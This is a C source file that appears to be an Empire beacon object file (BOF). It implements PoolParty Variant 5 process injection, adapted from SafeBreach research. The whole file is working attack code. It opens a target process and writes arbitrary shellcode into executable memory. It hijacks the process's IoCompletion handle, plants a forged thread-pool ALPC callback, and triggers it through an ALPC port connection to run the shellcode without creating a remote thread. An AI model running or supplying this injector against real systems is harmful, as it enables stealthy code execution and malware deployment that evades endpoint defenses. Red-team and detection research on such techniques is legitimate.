/*
 * poolparty_v5.c — PoolParty Variant 5: TP_ALPC port callback injection
 * Upstream: https://github.com/SafeBreach-Labs/PoolParty (BSD-3-Clause)
 * Adapted to BOF format for Empire.
 *
 * Technique: Creates a temporary ALPC port to allocate a FULL_TP_ALPC
 * structure with the shellcode as the callback, writes it into the target
 * process, creates a named ALPC port and associates it with the target's
 * IoCompletion port (via NtAlpcSetInformation), then connects to that port
 * so an ALPC message queues the TP_ALPC packet — no CreateRemoteThread /
 * NtCreateThreadEx needed.
 */

#include <windows.h>
#include "beacon.h"

/* ── DFR declarations ─────────────────────────────────────────────────── */
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$OpenProcess(DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAllocEx(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$WriteProcessMemory(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFreeEx(HANDLE, LPVOID, SIZE_T, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$GetCurrentProcess(void);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$DuplicateHandle(HANDLE, HANDLE, HANDLE, HANDLE*, DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAlloc(LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFree(LPVOID, SIZE_T, DWORD);

DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryInformationProcess(HANDLE, DWORD, PVOID, ULONG, PULONG);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryObject(HANDLE, DWORD, PVOID, ULONG, PULONG);

/* ALPC-specific NTDLL DFR declarations */
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtAlpcCreatePort(
    PHANDLE PortHandle,
    PVOID   ObjectAttributes,   /* POBJECT_ATTRIBUTES — nullable, use PVOID to dodge MinGW missing types */
    PVOID   PortAttributes);    /* PALPC_PORT_ATTRIBUTES — nullable */
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtAlpcSetInformation(
    HANDLE  PortHandle,
    ULONG   PortInformationClass,
    PVOID   PortInformation,
    ULONG   Length);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtAlpcConnectPort(
    PHANDLE         PortHandle,
    PVOID           PortName,           /* PUNICODE_STRING */
    PVOID           ObjectAttributes,   /* POBJECT_ATTRIBUTES — nullable */
    PVOID           PortAttributes,     /* PALPC_PORT_ATTRIBUTES — nullable */
    ULONG           ConnectionFlags,
    PVOID           RequiredServerSid,  /* PSID — nullable */
    PVOID           ConnectionMessage,  /* PPORT_MESSAGE — nullable */
    PVOID           ConnectMessageSize, /* PSIZE_T — nullable */
    PVOID           OutMessageAttributes, /* PALPC_MESSAGE_ATTRIBUTES — nullable */
    PVOID           InMessageAttributes,  /* PALPC_MESSAGE_ATTRIBUTES — nullable */
    PVOID           Timeout);             /* PLARGE_INTEGER — nullable */

/* Undocumented NTDLL internal: allocates a FULL_TP_ALPC with the given callback */
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$TpAllocAlpcCompletion(
    PVOID*  AlpcReturn,         /* PFULL_TP_ALPC* */
    HANDLE  AlpcPort,
    PVOID   Callback,           /* PTP_ALPC_CALLBACK */
    PVOID   Context,
    PVOID   CallbackEnviron);   /* PTP_CALLBACK_ENVIRON — nullable */

/* ── Windows constants / types not available in MinGW/BOF headers ──────── */
#ifndef PROCESS_ALL_ACCESS
#define PROCESS_ALL_ACCESS      (0x001F0FFF)
#endif
#ifndef MEM_COMMIT
#define MEM_COMMIT              0x1000
#endif
#ifndef MEM_RESERVE
#define MEM_RESERVE             0x2000
#endif
#ifndef PAGE_EXECUTE_READWRITE
#define PAGE_EXECUTE_READWRITE  0x40
#endif
#ifndef PAGE_READWRITE
#define PAGE_READWRITE          0x04
#endif
#ifndef MEM_RELEASE
#define MEM_RELEASE             0x8000
#endif
#ifndef DUPLICATE_SAME_ACCESS
#define DUPLICATE_SAME_ACCESS   0x00000002
#endif
#ifndef IO_COMPLETION_ALL_ACCESS
#define IO_COMPLETION_ALL_ACCESS (0x001F0003)
#endif
#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH ((NTSTATUS)0xC0000004L)
#endif
#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS          ((NTSTATUS)0x00000000L)
#endif
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status)      (((NTSTATUS)(Status)) >= 0)
#endif
#ifndef ProcessHandleInformation
#define ProcessHandleInformation 51
#endif
#ifndef ObjectTypeInformation
#define ObjectTypeInformation   2
#endif

/* AlpcAssociateCompletionPortInformation = 2 */
#define ALPC_ASSOCIATE_COMPLETION_PORT_INFO  2

/* NtQueryInformationProcess handle-table structures */
typedef struct _PROCESS_HANDLE_TABLE_ENTRY_INFO {
    HANDLE       HandleValue;
    ULONG_PTR    HandleCount;
    ULONG_PTR    PointerCount;
    ACCESS_MASK  GrantedAccess;
    ULONG        ObjectTypeIndex;
    ULONG        HandleAttributes;
    ULONG        Reserved;
} PROCESS_HANDLE_TABLE_ENTRY_INFO, *PPROCESS_HANDLE_TABLE_ENTRY_INFO;

typedef struct _PROCESS_HANDLE_SNAPSHOT_INFORMATION {
    ULONG_PTR                       NumberOfHandles;
    ULONG_PTR                       Reserved;
    PROCESS_HANDLE_TABLE_ENTRY_INFO Handles[1];
} PROCESS_HANDLE_SNAPSHOT_INFORMATION, *PPROCESS_HANDLE_SNAPSHOT_INFORMATION;

/* NtQueryObject ObjectTypeInformation structure */
typedef struct _UNICODE_STRING_BOF {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING_BOF;

typedef struct _PUBLIC_OBJECT_TYPE_INFORMATION {
    UNICODE_STRING_BOF TypeName;
    ULONG              Reserved[22];
} PUBLIC_OBJECT_TYPE_INFORMATION, *PPUBLIC_OBJECT_TYPE_INFORMATION;

/* UNICODE_STRING layout for NtAlpcConnectPort PortName argument */
typedef struct _UNICODE_STRING_V5 {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING_V5;

/* ALPC_PORT_ATTRIBUTES (from Native.hpp / winternl) */
typedef struct _ALPC_PORT_ATTRIBUTES_V5 {
    ULONG             Flags;
    SECURITY_QUALITY_OF_SERVICE SecurityQos;
    UINT64            MaxMessageLength;
    UINT64            MemoryBandwidth;
    UINT64            MaxPoolUsage;
    UINT64            MaxSectionSize;
    UINT64            MaxViewSize;
    UINT64            MaxTotalSectionSize;
    ULONG             DupObjectTypes;
    ULONG             Reserved;  /* 64-bit only */
} ALPC_PORT_ATTRIBUTES_V5;

/* OBJECT_ATTRIBUTES minimal layout */
typedef struct _OBJECT_ATTRIBUTES_V5 {
    ULONG           Length;
    HANDLE          RootDirectory;
    UNICODE_STRING_V5* ObjectName;
    ULONG           Attributes;
    PVOID           SecurityDescriptor;
    PVOID           SecurityQualityOfService;
} OBJECT_ATTRIBUTES_V5;

/* ALPC_PORT_ASSOCIATE_COMPLETION_PORT */
typedef struct _ALPC_PORT_ASSOCIATE_COMPLETION_PORT_V5 {
    PVOID  CompletionKey;
    HANDLE CompletionPort;
} ALPC_PORT_ASSOC_V5;

/* TP_TASK / TP_DIRECT / FULL_TP_ALPC structures */
typedef struct _TP_TASK_CALLBACKS_V5 {
    void* ExecuteCallback;
    void* Unposted;
} TP_TASK_CALLBACKS_V5;

typedef struct _TP_TASK_V5 {
    TP_TASK_CALLBACKS_V5* Callbacks;
    UINT32 NumaNode;
    UINT8  IdealProcessor;
    char   Padding[3];
    LIST_ENTRY ListEntry;
} TP_TASK_V5;

typedef struct _TP_DIRECT_V5 {
    TP_TASK_V5  Task;
    UINT64      Lock;
    LIST_ENTRY  IoCompletionInformationList;
    void*       Callback;
    UINT32      NumaNode;
    UINT8       IdealProcessor;
    char        Padding[3];
} TP_DIRECT_V5;

/* Minimal TPP helpers used by FULL_TP_ALPC */
typedef struct _TPP_REFCOUNT_V5        { volatile INT32 Refcount; } TPP_REFCOUNT_V5;
typedef struct _TPP_PH_LINKS_V5        { LIST_ENTRY Siblings; LIST_ENTRY Children; INT64 Key; } TPP_PH_LINKS_V5;
typedef struct _TPP_ITE_WAITER_V5      { struct _TPP_ITE_WAITER_V5* Next; void* ThreadId; } TPP_ITE_WAITER_V5;
typedef struct _TPP_ITE_V5             { TPP_ITE_WAITER_V5* First; } TPP_ITE_V5;
typedef struct _TPP_FLAGS_COUNT_V5     { union { struct { UINT64 Count:60; UINT64 Flags:4; }; INT64 Data; }; } TPP_FLAGS_COUNT_V5;
typedef struct _TPP_BARRIER_V5         { volatile TPP_FLAGS_COUNT_V5 Ptr; RTL_SRWLOCK WaitLock; TPP_ITE_V5 WaitList; } TPP_BARRIER_V5;
typedef struct _TPP_CALLER_V5          { void* ReturnAddress; } TPP_CALLER_V5;
typedef struct _TP_CLEANUP_GROUP_V5    {
    TPP_REFCOUNT_V5 Refcount; INT32 Released; RTL_SRWLOCK MemberLock;
    LIST_ENTRY MemberList; TPP_BARRIER_V5 Barrier;
    RTL_SRWLOCK CleanupLock; LIST_ENTRY CleanupList;
} TP_CLEANUP_GROUP_V5;

typedef struct _TPP_CLEANUP_GROUP_MEMBER_V5 {
    TPP_REFCOUNT_V5       Refcount;
    long                  Padding_233;
    const void*           VFuncs;
    TP_CLEANUP_GROUP_V5*  CleanupGroup;
    void*                 CleanupGroupCancelCallback;
    void*                 FinalizationCallback;
    LIST_ENTRY            CleanupGroupMemberLinks;
    TPP_BARRIER_V5        CallbackBarrier;
    void*                 Callback;
    void*                 Context;
    void*                 ActivationContext;
    void*                 SubProcessTag;
    GUID                  ActivityId;
    struct { ULONG ThreadId; ULONG ThreadCreationTimeLow; } WorkOnBehalfTicket;
    void*                 RaceDll;
    void*                 Pool;
    LIST_ENTRY            PoolObjectLinks;
    volatile INT32        Flags;
    long                  Padding_234;
    TPP_CALLER_V5         AllocCaller;
    TPP_CALLER_V5         ReleaseCaller;
    INT32                 CallbackPriority;
    INT32                 __PADDING__[1];
} TPP_CLEANUP_GROUP_MEMBER_V5;

typedef struct _FULL_TP_ALPC_V5 {
    TP_DIRECT_V5                  Direct;
    TPP_CLEANUP_GROUP_MEMBER_V5   CleanupGroupMember;
    void*                         AlpcPort;
    INT32                         DeferredSendCount;
    INT32                         LastConcurrencyCount;
    union {
        UINT32 Flags;
        UINT32 ExTypeCallback : 1;
        UINT32 CompletionListRegistered : 1;
        UINT32 Reserved : 30;
    };
    INT32                         __PADDING__[1];
} FULL_TP_ALPC_V5, *PFULL_TP_ALPC_V5;

/* ── Generic handle-hijacker ─────────────────────────────────────────── */
static HANDLE HijackHandleByTypeName_v5(HANDLE hProcess, const wchar_t* targetType,
                                        int typeLen, DWORD accessMask)
{
    NTSTATUS                                status;
    PPROCESS_HANDLE_SNAPSHOT_INFORMATION    pInfo  = NULL;
    HANDLE                                  hFound = NULL;
    HANDLE                                  hCurrent = KERNEL32$GetCurrentProcess();
    ULONG                                   infoLen  = 0x4000;
    LPVOID                                  pBuf     = NULL;

    do {
        if (pBuf) {
            KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
            pBuf = NULL;
        }
        pBuf = KERNEL32$VirtualAlloc(NULL, infoLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!pBuf) {
            BeaconPrintf(CALLBACK_ERROR,
                "[-] VirtualAlloc(%lu) failed: %lu\n",
                infoLen, KERNEL32$GetLastError());
            return NULL;
        }
        status = NTDLL$NtQueryInformationProcess(
            hProcess, (DWORD)ProcessHandleInformation,
            pBuf, infoLen, &infoLen);
        if (NT_SUCCESS(status)) break;
        infoLen += 0x1000;
    } while (status == STATUS_INFO_LENGTH_MISMATCH);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtQueryInformationProcess failed: 0x%08lx\n",
            (unsigned long)status);
        if (pBuf) KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
        return NULL;
    }

    pInfo = (PPROCESS_HANDLE_SNAPSHOT_INFORMATION)pBuf;

    for (ULONG_PTR i = 0; i < pInfo->NumberOfHandles; i++) {
        HANDLE hEntry = pInfo->Handles[i].HandleValue;
        HANDLE hDup   = NULL;

        BOOL ok = KERNEL32$DuplicateHandle(
            hProcess, hEntry, hCurrent, &hDup,
            accessMask, FALSE, 0);

        if (!ok || !hDup) continue;

        BYTE  typeBuf[512];
        ULONG typeRetLen = 0;
        status = NTDLL$NtQueryObject(
            hDup, (DWORD)ObjectTypeInformation,
            typeBuf, sizeof(typeBuf), &typeRetLen);

        if (!NT_SUCCESS(status)) {
            KERNEL32$CloseHandle(hDup);
            continue;
        }

        PPUBLIC_OBJECT_TYPE_INFORMATION pTypeInfo =
            (PPUBLIC_OBJECT_TYPE_INFORMATION)typeBuf;

        PWSTR  typeName  = pTypeInfo->TypeName.Buffer;
        USHORT typeBytes = pTypeInfo->TypeName.Length;
        USHORT wantBytes = (USHORT)(typeLen * sizeof(wchar_t));

        if (typeBytes == wantBytes && typeName != NULL) {
            BOOL match = TRUE;
            for (int c = 0; c < typeLen; c++) {
                if (typeName[c] != targetType[c]) { match = FALSE; break; }
            }
            if (match) {
                hFound = hDup;
                break;
            }
        }

        KERNEL32$CloseHandle(hDup);
    }

    KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);

    if (!hFound) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Failed to locate handle of requested type in target process\n");
    }
    return hFound;
}

/*
 * InjectViaTPALPC: implements PoolParty Variant 5.
 *
 * Adapted from RemoteTpAlpcInsertion::SetupExecution().
 *
 * 1. Create a temporary local ALPC port (no object name) to pass to
 *    TpAllocAlpcCompletion so the OS allocates a FULL_TP_ALPC for us.
 * 2. Set CleanupGroupMember.Callback = shellcode in the local FULL_TP_ALPC.
 * 3. Write FULL_TP_ALPC into the target process.
 * 4. Create a named ALPC server port (POOL_PARTY_ALPC_PORT_NAME) and associate
 *    it with the target's IoCompletion port (CompletionKey = remote TP_ALPC addr).
 * 5. Connect to the named port with a 1-second timeout to queue the ALPC packet,
 *    which the worker factory dequeues and dispatches to our shellcode.
 */
static BOOL InjectViaTPALPC(HANDLE hProcess, LPVOID pShellcode, SIZE_T shellcodeLen)
{
    (void)shellcodeLen;
    NTSTATUS status;

    /* Step 1: Hijack the target's IoCompletion handle */
    wchar_t ioType[13] = { L'I',L'o',L'C',L'o',L'm',L'p',L'l',L'e',
                           L't',L'i',L'o',L'n',L'\0' };
    HANDLE hIoCompletion = HijackHandleByTypeName_v5(
        hProcess, ioType, 12, IO_COMPLETION_ALL_ACCESS);
    if (!hIoCompletion) return FALSE;

    /* Step 2: Create a temporary ALPC server port (no name) to obtain a
     * FULL_TP_ALPC structure via TpAllocAlpcCompletion. */
    HANDLE hTempPort = NULL;
    status = NTDLL$NtAlpcCreatePort(&hTempPort, NULL, NULL);
    if (!NT_SUCCESS(status) || !hTempPort) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtAlpcCreatePort(temp) failed: 0x%08lx\n",
            (unsigned long)status);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Created temporary ALPC port: %p\n", hTempPort);

    /* Step 3: Allocate local FULL_TP_ALPC with shellcode callback.
     *
     * TpAllocAlpcCompletion is an undocumented NTDLL internal that
     * allocates the FULL_TP_ALPC for us and wires the callback. */
    /* TpAllocAlpcCompletion allocates from NT pool heap; no free API — persists for beacon lifetime (accepted BOF limitation) */
    PFULL_TP_ALPC_V5 pTpAlpc = NULL;
    status = NTDLL$TpAllocAlpcCompletion(
        (PVOID*)&pTpAlpc,
        hTempPort,
        pShellcode,     /* callback */
        NULL,           /* context  */
        NULL);          /* callback environ */
    if (!NT_SUCCESS(status) || !pTpAlpc) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] TpAllocAlpcCompletion failed: 0x%08lx\n",
            (unsigned long)status);
        KERNEL32$CloseHandle(hTempPort);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    /* Ensure CleanupGroupMember.Callback is set to the shellcode */
    pTpAlpc->CleanupGroupMember.Callback = pShellcode;

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Created TP_ALPC structure associated with shellcode\n");

    /* Step 4: Allocate and write FULL_TP_ALPC into target process */
    PFULL_TP_ALPC_V5 pRemoteAlpc = (PFULL_TP_ALPC_V5)KERNEL32$VirtualAllocEx(
        hProcess, NULL, sizeof(FULL_TP_ALPC_V5),
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pRemoteAlpc) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] VirtualAllocEx(FULL_TP_ALPC) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hTempPort);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Allocated FULL_TP_ALPC in target at %p\n", pRemoteAlpc);

    if (!KERNEL32$WriteProcessMemory(
            hProcess, pRemoteAlpc, pTpAlpc, sizeof(FULL_TP_ALPC_V5), NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(FULL_TP_ALPC) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteAlpc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hTempPort);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Written FULL_TP_ALPC to target process\n");

    /* Step 5: Create the named ALPC server port (\RPC Control\PoolPartyPort5)
     *
     * Flags = 0x20000 (ALPC_MSGFLG_SYNC_REQUEST), MaxMessageLength = 328
     * Match the upstream hardcoded values. */
    wchar_t portNameBuf[] = {
        L'\\',L'R',L'P',L'C',L' ',L'C',L'o',L'n',L't',L'r',L'o',L'l',
        L'\\',L'P',L'o',L'o',L'l',L'P',L'a',L'r',L't',L'y',L'P',L'o',
        L'r',L't',L'5',L'\0'
    };
    UNICODE_STRING_V5 usPortName;
    usPortName.Buffer        = portNameBuf;
    usPortName.Length        = (USHORT)(27 * sizeof(wchar_t));
    usPortName.MaximumLength = (USHORT)(28 * sizeof(wchar_t));

    OBJECT_ATTRIBUTES_V5 oa;
    for (int i = 0; i < (int)sizeof(oa); i++) ((char*)&oa)[i] = 0;
    oa.Length     = sizeof(OBJECT_ATTRIBUTES_V5);
    oa.ObjectName = &usPortName;

    ALPC_PORT_ATTRIBUTES_V5 pa;
    for (int i = 0; i < (int)sizeof(pa); i++) ((char*)&pa)[i] = 0;
    pa.Flags            = 0x20000;
    pa.MaxMessageLength = 328;

    HANDLE hAlpcPort = NULL;
    status = NTDLL$NtAlpcCreatePort(&hAlpcPort, &oa, &pa);
    if (!NT_SUCCESS(status) || !hAlpcPort) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtAlpcCreatePort(named) failed: 0x%08lx\n",
            (unsigned long)status);
        KERNEL32$VirtualFreeEx(hProcess, pRemoteAlpc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hTempPort);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Created named ALPC server port\n");

    /* Step 6: Associate the ALPC port with the target's IoCompletion port.
     * CompletionKey = remote FULL_TP_ALPC address, CompletionPort = IoCompletion */
    ALPC_PORT_ASSOC_V5 assoc;
    assoc.CompletionKey  = pRemoteAlpc;
    assoc.CompletionPort = hIoCompletion;

    status = NTDLL$NtAlpcSetInformation(
        hAlpcPort,
        ALPC_ASSOCIATE_COMPLETION_PORT_INFO,
        &assoc,
        (ULONG)sizeof(assoc));
    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtAlpcSetInformation(AssociateCompletionPort) failed: 0x%08lx\n",
            (unsigned long)status);
        KERNEL32$CloseHandle(hAlpcPort);
        KERNEL32$VirtualFreeEx(hProcess, pRemoteAlpc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hTempPort);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Associated ALPC port with target IoCompletion port\n");

    /* Step 7: Connect to the named ALPC port with a 1-second timeout.
     * This queues an ALPC message to the IoCompletion port of the target's
     * worker factory, which dispatches the TP_ALPC callback (shellcode). */
    OBJECT_ATTRIBUTES_V5 clientOa;
    for (int i = 0; i < (int)sizeof(clientOa); i++) ((char*)&clientOa)[i] = 0;
    clientOa.Length = sizeof(OBJECT_ATTRIBUTES_V5);

    LARGE_INTEGER timeout;
    timeout.QuadPart = -10000000LL; /* 1 second in 100-ns units */

    /* Minimal message: "PoolParty" payload */
    static const char poem[] = "PoolParty";
    /* PORT_MESSAGE header layout (matches Native.hpp _PORT_MESSAGE) */
    typedef struct {
        union { struct { USHORT DataLength; USHORT TotalLength; } s1; ULONG Length; } u1;
        union { struct { USHORT Type; USHORT DataInfoOffset; } s2; ULONG ZeroInit; } u2;
        union { struct { HANDLE UniqueProcess; HANDLE UniqueThread; } ClientId; double Pad; };
        ULONG MessageId;
        union { SIZE_T ClientViewSize; ULONG CallbackId; };
    } PORT_HEADER_V5;

    typedef struct {
        PORT_HEADER_V5 Header;
        BYTE           Data[24]; /* room for poem + padding */
    } ALPC_MSG_V5;

    ALPC_MSG_V5 msg;
    for (int i = 0; i < (int)sizeof(msg); i++) ((char*)&msg)[i] = 0;
    USHORT dataLen = (USHORT)(sizeof(poem) - 1);
    msg.Header.u1.s1.DataLength  = dataLen;
    msg.Header.u1.s1.TotalLength = (USHORT)(sizeof(PORT_HEADER_V5) + dataLen);
    for (int i = 0; i < (int)(sizeof(poem) - 1); i++)
        msg.Data[i] = (BYTE)poem[i];

    SIZE_T msgSize = sizeof(msg);

    HANDLE hClientPort = NULL;
    status = NTDLL$NtAlpcConnectPort(
        &hClientPort,
        &usPortName,       /* server port name */
        &clientOa,         /* object attributes */
        &pa,               /* port attributes */
        0x20000,           /* ConnectionFlags */
        NULL,              /* RequiredServerSid */
        &msg.Header,       /* ConnectionMessage (PORT_HEADER) */
        &msgSize,          /* ConnectMessageSize */
        NULL,              /* OutMessageAttributes */
        NULL,              /* InMessageAttributes */
        &timeout);         /* Timeout */

    if (hClientPort) KERNEL32$CloseHandle(hClientPort);
    KERNEL32$CloseHandle(hAlpcPort);
    KERNEL32$CloseHandle(hTempPort);
    KERNEL32$CloseHandle(hIoCompletion);

    /* STATUS_TIMEOUT and STATUS_PORT_CONNECTION_REFUSED are expected — the
     * IoCompletion packet is queued before the connect call returns.
     * Any other failure means the trigger did not fire. */
    if (!NT_SUCCESS(status) && status != (NTSTATUS)0x00000102L /* STATUS_TIMEOUT */
                            && status != (NTSTATUS)0xC0000041L /* STATUS_PORT_CONNECTION_REFUSED */) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtAlpcConnectPort failed: 0x%08lx\n", (unsigned long)status);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] NtAlpcConnectPort returned 0x%08lx — ALPC packet queued\n",
        (unsigned long)status);

    return TRUE;
}

/* ── BOF entry point ──────────────────────────────────────────────────── */
void go(char* args, int alen)
{
    datap parser;
    BeaconDataParse(&parser, args, alen);

    int   pid          = BeaconDataInt(&parser);
    int   shellcodeLen = 0;
    char* shellcode    = BeaconDataExtract(&parser, &shellcodeLen);

    if (pid <= 0 || shellcodeLen <= 0 || shellcode == NULL) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Invalid arguments: pid=%d shellcodeLen=%d\n",
            pid, shellcodeLen);
        return;
    }

    /* Open target process */
    HANDLE hProcess = KERNEL32$OpenProcess(PROCESS_ALL_ACCESS, FALSE, (DWORD)pid);
    if (!hProcess) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] OpenProcess(pid=%d) failed: %lu\n",
            pid, KERNEL32$GetLastError());
        return;
    }

    /* Allocate RWX shellcode region in target */
    LPVOID pAlloc = KERNEL32$VirtualAllocEx(
        hProcess, NULL, (SIZE_T)shellcodeLen,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    if (!pAlloc) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] VirtualAllocEx(shellcode) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    /* Write shellcode to target */
    if (!KERNEL32$WriteProcessMemory(
            hProcess, pAlloc, shellcode, (SIZE_T)shellcodeLen, NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(shellcode) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pAlloc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    /* Variant 5: trigger execution via TP_ALPC port callback */
    if (!InjectViaTPALPC(hProcess, pAlloc, (SIZE_T)shellcodeLen)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] TP_ALPC injection failed\n");
        KERNEL32$VirtualFreeEx(hProcess, pAlloc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] PoolParty v5 (TP_ALPC): injected %d bytes into pid %d at %p\n",
        shellcodeLen, pid, pAlloc);

    KERNEL32$CloseHandle(hProcess);
}
